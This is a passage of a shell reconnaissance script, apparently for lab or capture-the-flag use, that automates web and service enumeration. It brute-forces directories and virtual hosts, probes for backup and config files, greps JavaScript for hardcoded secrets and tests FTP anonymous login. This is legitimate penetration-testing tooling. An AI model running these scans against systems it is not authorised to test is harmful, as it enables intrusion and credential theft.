    if echo "$_body" | grep -qi 'wp-content\|wp-includes\|wordpress'; then
      _cms="WordPress"
    elif echo "$_body" | grep -qi 'joomla'; then
      _cms="Joomla"
    elif echo "$_body" | grep -qi 'drupal'; then
      _cms="Drupal"
    elif echo "$_body" | grep -qi 'roundcube'; then
      _cms="Roundcube"
    elif [ -n "$_powered" ] && echo "$_powered" | grep -qi 'express'; then
      _cms="Express.js"
    fi

    if [ -n "$_cms" ]; then
      hi "CMS detected: $_cms"
      _rec "[ENUM] $_cms detected on :$_hp — search for known vulns and default creds"
      case "$_cms" in
        WordPress)
          if [ "$WORDLIST_COMPANION" -eq 1 ]; then
            info "wpscan delegated to the separate wordlist shell"
          elif [ "$FAST" -eq 0 ] && _has wpscan; then
            _wp_enum="vp,vt,u"
            [ "$MEDIUM" -eq 1 ] && _wp_enum="vp,u"
            info "Running wpscan..."
            _run_logged "WPScan on :$_hp" "${OUTDIR:+$OUTDIR/wpscan_${_hp}.txt}" \
              timeout -k 5s 60s wpscan --url "$_base" --enumerate "$_wp_enum" --no-banner
          elif [ "$FAST" -eq 1 ]; then
            info "wpscan skipped in this profile"
          else
            warn "wpscan not installed — install for WordPress enum"
            _rec "[WARN] WordPress follow-up skipped on :$_hp (wpscan missing)"
          fi
          ;;
      esac
    else
      info "No common CMS detected"
    fi

    # ── Directory bruteforce ──
    if [ "$FAST" -eq 0 ] && [ "$WORDLIST_COMPANION" -eq 0 ]; then
      section "DIRECTORY SCAN — :$_hp"
      _dir_wordlist="$GOBUSTER_WORDLIST"
      [ "$MEDIUM" -eq 1 ] && _dir_wordlist="$GOBUSTER_MEDIUM_WORDLIST"
      _run_gobuster_directory "$_base" "$_hp" "$_dir_wordlist"
    fi

    # ── VHost discovery ──
    if [ "$FAST" -eq 0 ] && [ "$WORDLIST_COMPANION" -eq 0 ]; then
    section "VHOST SCAN — :$_hp"

    if [ "$TARGET_IS_IP" -eq 1 ] && [ -z "${SLRECON_VHOST_DOMAIN:-}" ]; then
      warn "Target è un IP — VHost scan saltato (usa SLRECON_VHOST_DOMAIN=target.htb per abilitarlo)"
      _rec "[INFO] VHost scan skipped on :$_hp (target is an IP; set SLRECON_VHOST_DOMAIN=<domain>)"
    else
    _vhost_wl=""
    if [ "$MEDIUM" -eq 1 ]; then
      _vhost_wl=$(_find_wordlist "/usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt")
    else
      _vhost_wl=$(_find_wordlist "/usr/share/seclists/Discovery/DNS/subdomains-top1million-20000.txt")
    fi
    if [ -z "$_vhost_wl" ]; then
      _vhost_wl=$(_find_wordlist "/usr/share/seclists/Discovery/DNS/namelist.txt")
    fi
    if [ -z "$_vhost_wl" ]; then
      for _vwl in /usr/share/wordlists/amass/subdomains-top1mil-5000.txt; do
        [ -f "$_vwl" ] && _vhost_wl="$_vwl" && break
      done
    fi

    if [ -z "$_vhost_wl" ]; then
      warn "No subdomain wordlist — skipping VHost scan (installa con: sudo apt install seclists)"
      _rec "[WARN] VHost scan skipped on :$_hp (subdomain wordlist missing)"
    else
      _run_ffuf_vhost "$_base" "$_hp" "$_vhost_wl"
    fi
    fi
    fi

    # ── Backup file probe ──
    _bpaths="index.php index.html config.php wp-config.php .htaccess web.config"
    [ "$GENTLE" -eq 1 ] && _bpaths=""
    [ -n "$_bpaths" ] && emit_raw "\n${W}--- Backup file probe ---${N}"
    for _bpath in $_bpaths; do
      for _bext in .bak .old .save "~" .swp .orig .dist .txt .zip; do
        _burl="$_base/${_bpath}${_bext}"
        _bcode=$(curl -sk -o /dev/null -w '%{http_code}' -m 3 "$_burl" 2>/dev/null) || true
        if [ "$_bcode" = "200" ]; then
          hi "BACKUP: $_burl (200 OK)"
          _rec "[ENUM] Backup file accessible: $_burl — download and review"
        fi
      done
    done

    # ── JS analysis ──
    emit_raw "\n${W}--- JavaScript endpoint extraction ---${N}"
    _jsfiles=$(curl -sk -m 5 "$_base/" 2>/dev/null | grep -oE 'src="[^"]*\.js"' | sed 's/src="//;s/"//' | head -10) || true
    if [ -n "$_jsfiles" ]; then
      echo "$_jsfiles" | while read -r _js; do
        case "$_js" in
          http*) _jsurl="$_js" ;;
          /*)    _jsurl="$_base$_js" ;;
          *)     _jsurl="$_base/$_js" ;;
        esac
        _jscontent=$(curl -sk -m 5 "$_jsurl" 2>/dev/null) || true
        _endpoints=$(echo "$_jscontent" | grep -oE '["'"'"'](/api/[^"'"'"']+|/v[0-9]/[^"'"'"']+)' | sort -u | head -10) || true
        _secrets=$(echo "$_jscontent" | grep -oiE '(api_key|apikey|token|secret|password|authorization)['"'"'"\s]*[:=]['"'"'"\s]*[a-zA-Z0-9+/=_-]{8,}' | head -5) || true
        if [ -n "$_endpoints" ]; then
          warn "Endpoints in $_js:"
          echo "$_endpoints" | while read -r _ep; do emit "  $_ep"; done
        fi
        if [ -n "$_secrets" ]; then
          hi "Secrets in $_js:"
          echo "$_secrets" | while read -r _sec; do emit "  $_sec"; done
          _rec "[PRIVESC] Hardcoded secrets found in $_js — review immediately"
        fi
      done
    fi

    # ── Parameter discovery ──
    if _has arjun && [ "$FAST" -eq 0 ] && [ "$WORDLIST_COMPANION" -eq 0 ]; then
      emit_raw "\n${W}--- Parameter discovery ---${N}"
      _arjun_limit=30
      [ "$MEDIUM" -eq 1 ] && _arjun_limit=15
      info "Running arjun on $_base (max ${_arjun_limit}s)..."
      _run_logged "Arjun on :$_hp" "" \
        timeout -k 5s "${_arjun_limit}s" arjun -u "$_base/" -q -t 10
    elif [ "$FAST" -eq 0 ] && [ "$WORDLIST_COMPANION" -eq 0 ]; then
      warn "arjun not installed — parameter discovery skipped"
      _rec "[WARN] Parameter discovery skipped on :$_hp (arjun missing)"
    fi

    # ── Nikto ──
    if _has nikto && [ "$FAST" -eq 0 ] && [ "$WORDLIST_COMPANION" -eq 0 ]; then
      section "NIKTO — :$_hp"
      _nikto_limit=60
      [ "$MEDIUM" -eq 1 ] && _nikto_limit=30
      info "Running nikto (max ${_nikto_limit}s)..."
      _run_logged "Nikto on :$_hp" "" \
        timeout -k 5s "${_nikto_limit}s" nikto -h "$_base" -nointeractive -maxtime "${_nikto_limit}s" -Tuning 123bde
    elif [ "$FAST" -eq 0 ] && [ "$WORDLIST_COMPANION" -eq 0 ]; then
      warn "nikto not installed — web vulnerability scan skipped"
      _rec "[WARN] Nikto scan skipped on :$_hp (nikto missing)"
    fi

    # ── HTTrack mirror ──
    if _has httrack && [ "$FAST" -eq 0 ] && [ "$WORDLIST_COMPANION" -eq 0 ]; then
      _ht_outdir="$MIRROR_DIR"
      section "HTTRACK MIRROR — :$_hp"
      info "Mirroring site to $_ht_outdir ..."
      _run_logged "HTTrack on :$_hp" "${OUTDIR:+$OUTDIR/httrack_${_hp}.log}" \
        httrack "$_base" -O "$_ht_outdir" -r4 --quiet -%e0
      info "Mirror salvato in: $_ht_outdir"
    elif [ "$FAST" -eq 0 ] && [ "$WORDLIST_COMPANION" -eq 0 ]; then
      warn "httrack not installed — site mirror skipped"
      _rec "[WARN] HTTrack mirror skipped on :$_hp (httrack missing)"
    fi

  done

  SECTION_FILE=""; EV_PORT=""
  _step web done
  info "Web enumeration completed ($(_elapsed))"
}

# File comuni quando la root è vuota. Un percorso inesistente fa da riferimento
# per scartare i server che rispondono allo stesso modo a qualsiasi URL.
_probe_common_files() {
  emit_raw "\n${W}--- Common files ---${N}"
  _cf_fmt='%{http_code} %{size_download}'
  _cf_base=$(curl -sk -o /dev/null -w "$_cf_fmt" -m 3 "$_base/slr_missing_$$" 2>/dev/null) || true
  for _cf in index.html index.php index.asp index.aspx default.aspx home login admin \
             README.md readme.html sitemap.xml .git/HEAD .env server-status \
             .well-known/security.txt api phpinfo.php web.config; do
    _cf_res=$(curl -sk -o /dev/null -w "$_cf_fmt" -m 3 "$_base/$_cf" 2>/dev/null) || true
    [ "$_cf_res" = "$_cf_base" ] && continue
    case "$_cf_res" in
      200\ *|30[1278]\ *|401\ *|403\ *)
        info "/$_cf → HTTP ${_cf_res%% *} (${_cf_res#* } B)"
        _ev web tcp "$_hp" finding "/$_cf → HTTP ${_cf_res%% *}" \
          "path=/$_cf" "status=${_cf_res%% *}" "size=${_cf_res#* }"
        ;;
    esac
  done
}


# ══════════════════════════════════════════════════════════════
#              PHASE — WORDLISTS ONLY
# ══════════════════════════════════════════════════════════════
phase_wordlists() {
  EV_TYPE="wordlists"; EV_PORT=""
  _step wordlists running "raw/wordlists.txt"
  : > "$OUTDIR/wordlists.txt"
  _run_wordlists
  _step wordlists done
}

_run_wordlists() {
  phase_hdr "WORDLIST SCANS"

  _http_ports="$WORDLIST_HTTP_PORTS"
  [ -z "$_http_ports" ] && _http_ports=$(_http_ports_from "$OUTDIR/service_version.txt")
  if [ -z "$_http_ports" ]; then
    info "Detecting HTTP ports on $TARGET..."
    for _tp in 80 443 8080 8443 8000 3000 8888; do
      if nc -z -w 2 "$TARGET" "$_tp" 2>/dev/null; then
        _http_ports="$_http_ports $_tp"
      fi
    done
  fi

  if [ -z "$_http_ports" ]; then
    warn "No HTTP ports detected — skipping wordlist scans"
    return
  fi

  info "HTTP ports: $_http_ports"

  _PW_TMP=$(mktemp -d 2>/dev/null || echo "/tmp/.slrecon_parallel_$$")
  if [ ! -d "$_PW_TMP" ]; then
    mkdir "$_PW_TMP" 2>/dev/null || {
      warn "Could not create parallel wordlist workspace"
      _rec "[WARN] Parallel wordlist scans failed (temporary directory unavailable)"
      return
    }
  fi
  _PW_KEYS=""
  _PW_WORKERS=""
  _PW_READERS=""
  _PW_COUNT=0
  _PW_STOPPED="$_PW_TMP/stopped"

  for _hp in $_http_ports; do
    _proto=$(_web_proto "$_hp")
    _base="${_proto}://${TARGET}:${_hp}"

    EV_PORT="$_hp"
    section "PARALLEL WORDLIST SCANS — $_base"

    # The lightweight CMS probe is performed before the parallel group only to
    # decide whether WPScan is relevant.
    _body=$(curl -sk -m 5 "$_base/" 2>/dev/null) || true
    if echo "$_body" | grep -qi 'wp-content\|wp-includes\|wordpress'; then
      if _has wpscan; then
        info "Queueing WPScan on :$_hp"
        _start_parallel_wordlist_job "wpscan_${_hp}" "wpscan:${_hp}" "$_hp" \
          "${OUTDIR:+$OUTDIR/wpscan_${_hp}.txt}" \
          timeout -k 5s 60s wpscan --url "$_base" --enumerate vp,vt,u --no-banner
      else
        warn "wpscan not installed — WordPress scan skipped"
        _rec "[WARN] WordPress scan skipped on :$_hp (wpscan missing)"
      fi
    else
      info "WordPress not detected on :$_hp — WPScan not queued"
    fi

    # Feroxbuster is preferred for recursive content discovery. Gobuster stays
    # as a compatibility fallback when Feroxbuster is not installed.
    if [ ! -f "$GOBUSTER_WORDLIST" ]; then
      warn "Directory wordlist not found: $GOBUSTER_WORDLIST"
      warn "Installa SecLists con: sudo apt install seclists   (oppure: install seclists da slconsole)"
      _rec "[WARN] Directory scan skipped on :$_hp (wordlist missing)"
    elif _has feroxbuster; then
      info "Queueing Feroxbuster recursive scan on :$_hp (no time limit)"
      _fb_cal_size=$(_calibrate "$_base")
      _fb_extra=""
      if [ -n "$_fb_cal_size" ] && [ "$_fb_cal_size" -gt 0 ] 2>/dev/null; then
        _fb_extra="--filter-size $_fb_cal_size"
        info "Feroxbuster auto-filter: status 404, response size $_fb_cal_size"
      else
        info "Feroxbuster auto-filter: status 404"
      fi
      _start_parallel_wordlist_job "ferox_${_hp}" "ferox:${_hp}" "$_hp" \
        "${OUTDIR:+$OUTDIR/ferox_${_hp}.txt}" \
        feroxbuster -u "$_base" -w "$GOBUSTER_WORDLIST" -t 15 -d 2 -k --auto-tune -C 404 $_fb_extra
    elif _has gobuster; then
      warn "feroxbuster not installed — using Gobuster fallback"
      _rec "[INFO] Feroxbuster missing on :$_hp — Gobuster fallback used"
      _gb_cal_size=$(_calibrate "$_base")
      if [ -n "$_gb_cal_size" ]; then
        _start_parallel_wordlist_job "gobuster_${_hp}" "gobuster:${_hp}" "$_hp" \
          "${OUTDIR:+$OUTDIR/gobuster_${_hp}.txt}" \
          gobuster dir -u "$_base" -w "$GOBUSTER_WORDLIST" -t 15 --exclude-length "$_gb_cal_size"
      else
        _start_parallel_wordlist_job "gobuster_${_hp}" "gobuster:${_hp}" "$_hp" \
          "${OUTDIR:+$OUTDIR/gobuster_${_hp}.txt}" \
          gobuster dir -u "$_base" -w "$GOBUSTER_WORDLIST" -t 15
      fi
    else
      warn "feroxbuster and gobuster are missing — directory scan skipped"
      _rec "[WARN] Directory scan skipped on :$_hp (feroxbuster/gobuster missing)"
    fi

    _vhost_wl=""
    if [ "$TARGET_IS_IP" -eq 1 ] && [ -z "${SLRECON_VHOST_DOMAIN:-}" ]; then
      warn "Target è un IP — VHost scan saltato (usa SLRECON_VHOST_DOMAIN=target.htb per abilitarlo)"
      _rec "[INFO] VHost scan skipped on :$_hp (target is an IP; set SLRECON_VHOST_DOMAIN=<domain>)"
    elif [ -n "${SLRECON_VHOST_WORDLIST:-}" ] && [ -f "$SLRECON_VHOST_WORDLIST" ]; then
      _vhost_wl="$SLRECON_VHOST_WORDLIST"
    else
      _vhost_wl=$(_find_wordlist "/usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt")
      if [ -z "$_vhost_wl" ]; then
        _vhost_wl=$(_find_wordlist "/usr/share/seclists/Discovery/DNS/namelist.txt")
      fi
      if [ -z "$_vhost_wl" ]; then
        for _vwl in /usr/share/wordlists/amass/subdomains-top1mil-5000.txt; do
          [ -f "$_vwl" ] && _vhost_wl="$_vwl" && break
        done
      fi
    fi

    if [ "$TARGET_IS_IP" -eq 1 ] && [ -z "${SLRECON_VHOST_DOMAIN:-}" ]; then
      : # già segnalato sopra: VHost scan saltato perché il target è un IP
    elif [ -z "$_vhost_wl" ]; then
      warn "No subdomain wordlist — skipping VHost scan (installa con: sudo apt install seclists)"
      _rec "[WARN] VHost scan skipped on :$_hp (subdomain wordlist missing)"
    elif _has ffuf; then
      info "Queueing ffuf VHost scan on :$_hp with auto-calibration (no time limit)"
      _start_parallel_wordlist_job "vhost_${_hp}" "vhost:${_hp}" "$_hp" \
        "${OUTDIR:+$OUTDIR/ffuf_vhost_${_hp}.txt}" \
        ffuf -u "$_base/" -H "Host: FUZZ.$VHOST_DOMAIN" -w "$_vhost_wl" \
          -ac -mc 200,302,301,401,403 -t 15 -c -s
    else
      warn "ffuf not installed — VHost scan skipped"
      _rec "[WARN] VHost scan skipped on :$_hp (ffuf missing)"
    fi

    if _has arjun; then
      info "Queueing Arjun parameter scan on :$_hp (max 30s)"
      _start_parallel_wordlist_job "arjun_${_hp}" "arjun:${_hp}" "$_hp" \
        "${OUTDIR:+$OUTDIR/arjun_${_hp}.txt}" \
        timeout -k 5s 30s arjun -u "$_base/" -q -t 10
    else
      warn "arjun not installed — parameter discovery skipped"
      _rec "[WARN] Parameter discovery skipped on :$_hp (arjun missing)"
    fi

    if _has nikto; then
      info "Queueing Nikto on :$_hp (max 60s)"
      _start_parallel_wordlist_job "nikto_${_hp}" "nikto:${_hp}" "$_hp" \
        "${OUTDIR:+$OUTDIR/nikto_${_hp}.txt}" \
        timeout -k 5s 60s nikto -h "$_base" -nointeractive -maxtime 60s -Tuning 123bde
    else
      warn "nikto not installed — web vulnerability scan skipped"
      _rec "[WARN] Nikto scan skipped on :$_hp (nikto missing)"
    fi

    # ── HTTrack mirror ──
    if _has httrack; then
      _ht_outdir="$MIRROR_DIR"
      info "Queueing HTTrack mirror on :$_hp → $_ht_outdir"
      _start_parallel_wordlist_job "httrack_${_hp}" "httrack:${_hp}" "$_hp" \
        "${OUTDIR:+$OUTDIR/httrack_${_hp}.log}" \
        httrack "$_base" -O "$_ht_outdir" -r4 --quiet -%e0
    else
      warn "httrack not installed — site mirror skipped"
      _rec "[WARN] HTTrack mirror skipped on :$_hp (httrack missing)"
    fi

  done

  if [ "$_PW_COUNT" -eq 0 ]; then
    warn "No wordlist scanner could be started"
    _rec "[WARN] Wordlist phase completed without starting a scanner"
    rm -f "$_PW_TMP"/*.fifo "$_PW_TMP"/*.label 2>/dev/null || true
    rmdir "$_PW_TMP" 2>/dev/null || true
    return
  fi

  _pw_has_tty=0
  if [ -t 0 ] && [ -t 1 ]; then
    _pw_has_tty=1
    info "$_PW_COUNT scans running concurrently — press ENTER to stop all and continue recon"
  else
    info "$_PW_COUNT scans running concurrently (no interactive TTY; waiting for completion)"
  fi

    _pw_elapsed=0
    while :; do
      _pw_active=0
      for _pw_key in $_PW_KEYS; do
        [ -f "$_PW_TMP/${_pw_key}.status" ] || _pw_active=$((_pw_active + 1))
      done
      [ "$_pw_active" -eq 0 ] && break

      _pw_enter=1
      if [ -n "$WORDLIST_WORKER_RECS" ] && [ -f "${WORDLIST_WORKER_RECS%/*}/stop" ]; then
        break  # scansione principale interrotta: _cleanup ferma i job
      fi
      if [ "$_pw_has_tty" -eq 1 ]; then
        if _has python3; then
          python3 -c 'import os,select,sys
fd=os.open("/dev/tty", os.O_RDONLY | os.O_NONBLOCK)
ready=select.select([fd], [], [], 1)[0]
sys.exit(0 if ready and os.read(fd, 1) else 1)'
          _pw_enter=$?
        else
          command timeout --foreground 1s sh -c 'IFS= read -r _pw_key < /dev/tty'
          _pw_enter=$?
        fi
      fi
      if [ "$_pw_has_tty" -eq 1 ] && [ "$_pw_enter" -eq 0 ]; then
        : > "$_PW_STOPPED"
        for _pw_pid in $_PW_WORKERS; do
          kill -TERM "$_pw_pid" 2>/dev/null || true
        done
      else
        [ "$_pw_has_tty" -eq 1 ] || sleep 1
      fi
      _pw_elapsed=$((_pw_elapsed + 1))
      if [ $((_pw_elapsed % 10)) -eq 0 ]; then
        if [ "$_pw_has_tty" -eq 1 ]; then
          info "Parallel wordlist scans running (${_pw_elapsed}s, $_pw_active active) — press ENTER to stop all"
        else
          info "Parallel wordlist scans running (${_pw_elapsed}s, $_pw_active active)"
        fi
      fi
    done

    if [ "$_pw_active" -gt 0 ]; then exit 143; fi
    for _pw_pid in $_PW_WORKERS; do wait "$_pw_pid" 2>/dev/null || true; done
    _PW_WORKERS=""
    for _pw_pid in $_PW_READERS; do wait "$_pw_pid" 2>/dev/null || true; done

    if [ -f "$_PW_STOPPED" ]; then
      warn "Parallel wordlist group stopped by user — continuing recon"
      _rec "[WARN] Parallel wordlist scans stopped by user before completion"
    fi

  # ── Status summary ──
  for _pw_key in $_PW_KEYS; do
    _pw_label=$(cat "$_PW_TMP/${_pw_key}.label" 2>/dev/null || echo "$_pw_key")
    _pw_status=$(cat "$_PW_TMP/${_pw_key}.status" 2>/dev/null || echo 1)
    case "$_pw_status" in ''|*[!0-9]*) _pw_status=1 ;; esac
    if [ "$_pw_status" -eq 0 ]; then
      info "[$_pw_label] completed"
    elif [ -f "$_PW_STOPPED" ] && [ "$_pw_status" -eq 143 ]; then
      info "[$_pw_label] stopped by user"
    elif [ "$_pw_status" -eq 124 ] || [ "$_pw_status" -eq 137 ]; then
      warn "[$_pw_label] timed out"
      cp "$_PW_TMP/${_pw_key}.cmd" "$_SL_TMP/failed_cmd" 2>/dev/null
      grep -F "[$_pw_label]" "$OUTDIR/wordlists.txt" 2>/dev/null | tail -n 3 | tail -c 600 > "$_SL_TMP/failed_err"
      EV_PORT=${_pw_label##*:}
      _rec "[WARN] $_pw_label timed out"
    else
      warn "[$_pw_label] failed (exit $_pw_status)"
      cp "$_PW_TMP/${_pw_key}.cmd" "$_SL_TMP/failed_cmd" 2>/dev/null
      grep -F "[$_pw_label]" "$OUTDIR/wordlists.txt" 2>/dev/null | tail -n 3 | tail -c 600 > "$_SL_TMP/failed_err"
      EV_PORT=${_pw_label##*:}
      _rec "[WARN] $_pw_label failed (exit $_pw_status)"
    fi
  done

  rm -f "$_PW_TMP"/*.fifo "$_PW_TMP"/*.events "$_PW_TMP"/*.cmd "$_PW_TMP"/*.status "$_PW_TMP"/*.label "$_PW_STOPPED" 2>/dev/null || true
  rmdir "$_PW_TMP" 2>/dev/null || true

  info "Wordlist scans completed ($(_elapsed))"
}

# Launch the wordlist-only phase in another terminal/shell. The worker writes
# its live output and recommendations into a private coordination directory;
# the main scan imports both before generating the final report.
_start_wordlist_companion() {
  # Letto da stdin (curl ... | sh) non esiste un file da rilanciare: le
  # wordlist restano nella shell principale.
  if [ ! -f "$0" ]; then
    info "Script read from stdin — wordlist scans run in the main shell"
    return 1
  fi
  WORDLIST_COMPANION_DIR=$(mktemp -d 2>/dev/null || echo "/tmp/.slrecon_wordlists_$$")
  if [ ! -d "$WORDLIST_COMPANION_DIR" ]; then
    mkdir "$WORDLIST_COMPANION_DIR" 2>/dev/null || {
      warn "Could not create wordlist companion directory — running wordlists in the main shell"
      return 1
    }
  fi

  _WLC_LOG="$WORDLIST_COMPANION_DIR/output.log"
  _WLC_RECS="$WORDLIST_COMPANION_DIR/recommendations.txt"
  _WLC_STATUS="$WORDLIST_COMPANION_DIR/status"
  _WLC_DONE="$WORDLIST_COMPANION_DIR/done"
  _WLC_STARTED="$WORDLIST_COMPANION_DIR/started"
  : > "$_WLC_LOG"

  _wlc_ports=""
  [ -n "$SERVICES_FILE" ] && _wlc_ports=$(_http_ports_from "$SERVICES_FILE")

  _wlc_script=$(readlink -f "$0" 2>/dev/null || printf "%s" "$0")
  _wlc_code='
trap '\''[ -e "$6" ] || : > "$6"'\'' 0
: > "$7"
{
  sh "$1" "$2" --phase wordlists --wordlist-worker "$4" --wordlist-http-ports "$8" ${9:+--scan-dir "$9"}
  _worker_status=$?
  printf "%s\n" "$_worker_status" > "$5"
} 2>&1 | tee "$3"
'

  _wlc_launcher=""
  if [ -n "${TMUX:-}" ] && _has tmux; then
    tmux split-window -h sh -c "$_wlc_code" sh "$_wlc_script" "$TARGET" \
      "$_WLC_LOG" "$_WLC_RECS" "$_WLC_STATUS" "$_WLC_DONE" "$_WLC_STARTED" "$_wlc_ports" "$SCAN_DIR" \
      >/dev/null 2>&1 &
    _wlc_launcher=$!
  elif _has wt.exe && _has wsl.exe; then
    # wt.exe ri-parsa la command line e rompe i doppi apici annidati
    # (errore 0x80070002): il worker va in uno script su disco, si passa solo il path.
    _wlc_file="$WORDLIST_COMPANION_DIR/worker.sh"
    printf '%s\n' "$_wlc_code" > "$_wlc_file"
    if [ -n "${WSL_DISTRO_NAME:-}" ]; then
      wt.exe new-tab --title "SLRecon wordlists: $TARGET" wsl.exe -d "$WSL_DISTRO_NAME" -e \
        sh "$_wlc_file" "$_wlc_script" "$TARGET" "$_WLC_LOG" "$_WLC_RECS" \
        "$_WLC_STATUS" "$_WLC_DONE" "$_WLC_STARTED" "$_wlc_ports" "$SCAN_DIR" >/dev/null 2>&1 &
    else
      wt.exe new-tab --title "SLRecon wordlists: $TARGET" wsl.exe -e \
        sh "$_wlc_file" "$_wlc_script" "$TARGET" "$_WLC_LOG" "$_WLC_RECS" \
        "$_WLC_STATUS" "$_WLC_DONE" "$_WLC_STARTED" "$_wlc_ports" "$SCAN_DIR" >/dev/null 2>&1 &
    fi
    _wlc_launcher=$!
  elif _has gnome-terminal; then
    gnome-terminal --title="SLRecon wordlists: $TARGET" -- sh -c "$_wlc_code" sh \
      "$_wlc_script" "$TARGET" "$_WLC_LOG" "$_WLC_RECS" "$_WLC_STATUS" \
      "$_WLC_DONE" "$_WLC_STARTED" "$_wlc_ports" "$SCAN_DIR" >/dev/null 2>&1 &
    _wlc_launcher=$!
  elif _has konsole; then
    konsole --title "SLRecon wordlists: $TARGET" -e sh -c "$_wlc_code" sh \
      "$_wlc_script" "$TARGET" "$_WLC_LOG" "$_WLC_RECS" "$_WLC_STATUS" \
      "$_WLC_DONE" "$_WLC_STARTED" "$_wlc_ports" "$SCAN_DIR" >/dev/null 2>&1 &
    _wlc_launcher=$!
  elif _has x-terminal-emulator; then
    x-terminal-emulator -T "SLRecon wordlists: $TARGET" -e sh -c "$_wlc_code" sh \
      "$_wlc_script" "$TARGET" "$_WLC_LOG" "$_WLC_RECS" "$_WLC_STATUS" \
      "$_WLC_DONE" "$_WLC_STARTED" "$_wlc_ports" "$SCAN_DIR" >/dev/null 2>&1 &
    _wlc_launcher=$!
  elif _has xterm; then
    xterm -T "SLRecon wordlists: $TARGET" -e sh -c "$_wlc_code" sh \
      "$_wlc_script" "$TARGET" "$_WLC_LOG" "$_WLC_RECS" "$_WLC_STATUS" \
      "$_WLC_DONE" "$_WLC_STARTED" "$_wlc_ports" "$SCAN_DIR" >/dev/null 2>&1 &
    _wlc_launcher=$!
  fi

  _wlc_wait=0
  while [ ! -f "$_WLC_STARTED" ] && [ "$_wlc_wait" -lt 5 ]; do
    sleep 1
    _wlc_wait=$((_wlc_wait + 1))
  done

  if [ ! -f "$_WLC_STARTED" ]; then
    [ -n "$_wlc_launcher" ] && kill "$_wlc_launcher" 2>/dev/null || true
    warn "Separate terminal unavailable — wordlist worker will run in a background shell"
    sh -c "$_wlc_code" sh "$_wlc_script" "$TARGET" "$_WLC_LOG" "$_WLC_RECS" \
      "$_WLC_STATUS" "$_WLC_DONE" "$_WLC_STARTED" "$_wlc_ports" "$SCAN_DIR" >/dev/null 2>&1 &
    _wlc_wait=0
    while [ ! -f "$_WLC_STARTED" ] && [ "$_wlc_wait" -lt 3 ]; do
      sleep 1
      _wlc_wait=$((_wlc_wait + 1))
    done
  fi

  if [ ! -f "$_WLC_STARTED" ]; then
    warn "Wordlist companion failed to start — wordlist scans remain in the main shell"
    _rec "[WARN] Separate wordlist worker failed to start"
    rm -f "$_WLC_LOG" "$_WLC_RECS" "$_WLC_STATUS" "$_WLC_DONE" "$_WLC_STARTED" \
      "$WORDLIST_COMPANION_DIR/worker.sh"
    rmdir "$WORDLIST_COMPANION_DIR" 2>/dev/null || true
    WORDLIST_COMPANION_DIR=""
    return 1
  fi

  WORDLIST_COMPANION=1
  info "Wordlist scan started in a separate shell (${_wlc_ports:-HTTP auto-detection})"
  info "In that shell, press ENTER to stop all wordlist scans and continue"
  return 0
}

_finish_wordlist_companion() {
  [ "$WORDLIST_COMPANION" -eq 1 ] || return 0

  _wlc_elapsed=0
  while [ ! -f "$_WLC_DONE" ]; do
    sleep 1
    _wlc_elapsed=$((_wlc_elapsed + 1))
    # Finestra chiusa di forza: nessuno scriverà più il file "done".
    _wlc_pid=$(cat "$WORDLIST_COMPANION_DIR/pid" 2>/dev/null)
    if [ -n "$_wlc_pid" ] && ! kill -0 "$_wlc_pid" 2>/dev/null; then
      sleep 2
      [ -f "$_WLC_DONE" ] || { warn "Separate wordlist shell is gone"; break; }
    fi
    if [ $((_wlc_elapsed % 10)) -eq 0 ]; then
      info "Waiting for separate wordlist scan (${_wlc_elapsed}s elapsed)..."
    fi
  done

  _wlc_status=$(cat "$_WLC_STATUS" 2>/dev/null || echo 1)
  case "$_wlc_status" in ''|*[!0-9]*) _wlc_status=1 ;; esac
  [ -s "$_WLC_RECS" ] && cat "$_WLC_RECS" >> "$_RECS_FILE"

  if [ -n "$REPORT_FILE" ] && [ -f "$_WLC_LOG" ]; then
    {
      printf "\n═══════════════════════════════════════════════\n"
      printf "  SEPARATE WORDLIST SCAN OUTPUT\n"
      printf "═══════════════════════════════════════════════\n\n"
      _strip_colors < "$_WLC_LOG"
    } >> "$REPORT_FILE"
    info "Separate wordlist output attached to the report"
  fi

  if [ "$_wlc_status" -eq 0 ]; then
    info "Separate wordlist scan completed and merged into the final result"
  else
    warn "Separate wordlist scan ended with status $_wlc_status; partial output was attached"
    _rec "[WARN] Separate wordlist scan incomplete (exit $_wlc_status)"
  fi

  rm -f "$_WLC_LOG" "$_WLC_RECS" "$_WLC_STATUS" "$_WLC_DONE" "$_WLC_STARTED" \
    "$WORDLIST_COMPANION_DIR/worker.sh" "$WORDLIST_COMPANION_DIR/pid"
  rmdir "$WORDLIST_COMPANION_DIR" 2>/dev/null || true
  WORDLIST_COMPANION=0
}

# ══════════════════════════════════════════════════════════════
#              PHASE 3 — SERVICE ENUMERATION
# ══════════════════════════════════════════════════════════════
phase_services() {
  phase_hdr "SERVICE ENUMERATION"

  # Read open ports
  _ports="$OPEN_TCP_PORTS"
  _udp_ports="$OPEN_UDP_PORTS"
  _udp_known=0
  if [ -z "$_ports" ] && [ -f "$OUTDIR/open_ports.txt" ]; then
    _ports=$(cat "$OUTDIR/open_ports.txt")
  fi
  if [ -f "$OUTDIR/open_udp_ports.txt" ]; then
    _udp_known=1
    [ -z "$_udp_ports" ] && _udp_ports=$(cat "$OUTDIR/open_udp_ports.txt")
  fi
  EV_TYPE="service_version"; EV_PORT=""

  if [ -z "$_ports" ] && [ "$_udp_known" -eq 0 ]; then
    warn "No TCP/UDP port data — run ports phase first or provide scan results"
    return
  fi

  _has_port() { echo ",$_ports," | grep -q ",$1,"; }
  _has_udp_port() { echo ",$_udp_ports," | grep -q ",$1,"; }

  # ── FTP ──
  if _has_port 21; then
    section "FTP (21)"
    info "Testing anonymous login..."
    _ftp_out=$(curl -sS -m 10 "ftp://$TARGET/" --user "anonymous:anonymous" 2>&1)
    _ftp_status=$?
    if [ "$_ftp_status" -eq 0 ]; then
      hi "FTP anonymous login SUCCESSFUL"
      [ -n "$_ftp_out" ] && emit "$_ftp_out"
      [ -n "$OUTDIR" ] && echo "$_ftp_out" > "$OUTDIR/ftp_listing.txt"
      _rec "[PRIVESC] FTP anonymous login works — enumerate and download:"
      _rec "  → ftp $TARGET  (user: anonymous, pass: anonymous)"
      _rec "  → wget -m --no-passive ftp://anonymous:anonymous@$TARGET/"
      if echo "$_ftp_out" | grep -qiE '\.txt|\.conf|\.bak|\.xml|\.cfg|\.ini|\.sh|\.py|\.key|\.pem|id_rsa'; then
        _rec "  → Sensitive files detected in FTP listing — download immediately"
      fi
    elif [ "$_ftp_status" -eq 67 ]; then
      info "Anonymous login failed"
    else
